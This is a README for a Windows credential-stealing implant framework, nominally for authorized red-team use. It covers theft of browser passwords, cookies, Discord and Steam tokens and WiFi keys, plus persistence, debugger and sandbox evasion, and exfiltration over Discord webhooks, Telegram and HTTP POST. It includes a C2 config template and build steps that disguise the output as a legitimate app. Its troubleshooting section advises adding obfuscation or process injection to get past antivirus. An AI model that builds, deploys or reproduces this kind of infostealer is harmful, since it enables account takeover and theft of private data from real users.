# Red Team Implant Framework

A modular Windows credential stealer with anti-analysis, persistence, and C2 capabilities for authorized red team operations.

## Features

- **Browser Credential Theft**: Chrome, Edge, Brave, Opera, Vivaldi (passwords, cookies, history)
- **Application Token Harvesting**: Discord, Steam, FileZilla, PuTTY sessions
- **File Exfiltration**: Keyword and extension-based file searching
- **System Intelligence**: Screenshot capture, WiFi passwords, system info
- **Anti-Analysis**: Debugger/VM/sandbox detection
- **Persistence**: Registry, scheduled tasks, startup folder, services, WMI
- **C2 Channels**: Discord webhooks, Telegram, HTTP POST
- **Fileless Execution**: In-memory payload decryption and execution

## Requirements

- Windows 10/11 target
- Python 3.8+ for build system
- Nuitka for compilation
- Windows host for building (due to pywin32 dependency)

## Installation

```bash
# Create virtual environment
python -m venv venv
.\venv\Scripts\activate

# Install dependencies
pip install -r requirements.txt
```

Required packages:
- cryptography
- pywin32
- psutil
- pyperclip
- requests
- Pillow
- Nuitka

## Configuration

### 1. Edit config.py

```python
SECRETS = {
    # C2 Configuration
    "C2_PRIMARY": {
        "type": "discord_webhook",
        "url": "https://discord.com/api/webhooks/YOUR_ID/YOUR_TOKEN",
        "username": "System Monitor"
    },
    "C2_SECONDARY": {
        "type": "telegram_bot",
        "bot_token": "YOUR_BOT_TOKEN",
        "chat_id": "YOUR_CHAT_ID"
    },
    "C2_TERTIARY": {
        "type": "http_post",
        "url": "https://your-c2-server.com/api/upload"
    },
    "ENCRYPTION_PASSWORD": "USE_A_STRONG_PASSWORD_HERE",
}
```

### 2. Generate Encrypted Config

```bash
python config.py
```

Save the output key - you'll need it for the build step.

### 3. Configure Build

Edit `build.py`:
```python
FERNET_KEY = "YOUR_KEY_FROM_STEP_2"
OUTPUT_EXE_NAME = "LegitimateAppName.exe"
ICON_FILE = "icon.ico"
```

### 4. Build Executable

```bash
python build.py
```

Output will be in the `dist` folder.

## File Structure

| File | Purpose |
|------|---------|
| `config.py` | Generate encrypted configuration |
| `build.py` | Compile final executable |
| `loader.py` | Decrypts and executes payload in memory |
| `stealer.py` | Credential theft payload |
| `c2_comms.py` | C2 communication module |
| `persistence.py` | Persistence mechanisms |
| `utils.py` | Anti-analysis and utilities |

## Persistence Methods

The framework attempts persistence via:
1. Registry Run key
2. Scheduled Task (logon trigger)
3. Startup folder
4. Windows Service (if admin)
5. WMI Event Subscription (if admin)

## C2 Communication

Supports multiple exfiltration channels:
- Discord webhooks (primary)
- Telegram bot (secondary)
- HTTP POST (tertiary)

All data is encrypted with Fernet (AES-128) and signed with HMAC-SHA256.

## Anti-Analysis Checks

- Debugger detection (IsDebuggerPresent)
- Remote debugger detection (NtQueryInformationProcess)
- VM process detection (vmtoolsd, VBoxService, etc.)
- MAC address prefix checks (VMware: 00:0C:29, VirtualBox: 08:00:27)
- Sandboxie detection
- Analysis tool detection (Process Hacker, x64dbg, etc.)
- Timing-based sandbox detection

## Usage Notes

- Always test in isolated environments first
- Use strong, unique encryption passwords
- Configure C2 endpoints before deployment
- Consider antivirus evasion requirements for your engagement
- All modules are designed for authorized security testing only

## Troubleshooting

**Build fails with missing module errors:**
Ensure all packages in requirements.txt are installed in your build environment.

**Executable detected by antivirus:**
Consider additional obfuscation, packing, or process injection techniques for your engagement.

**C2 not receiving data:**
Verify webhook URLs and network connectivity. Check firewall rules.
# Pandora
# Pandora
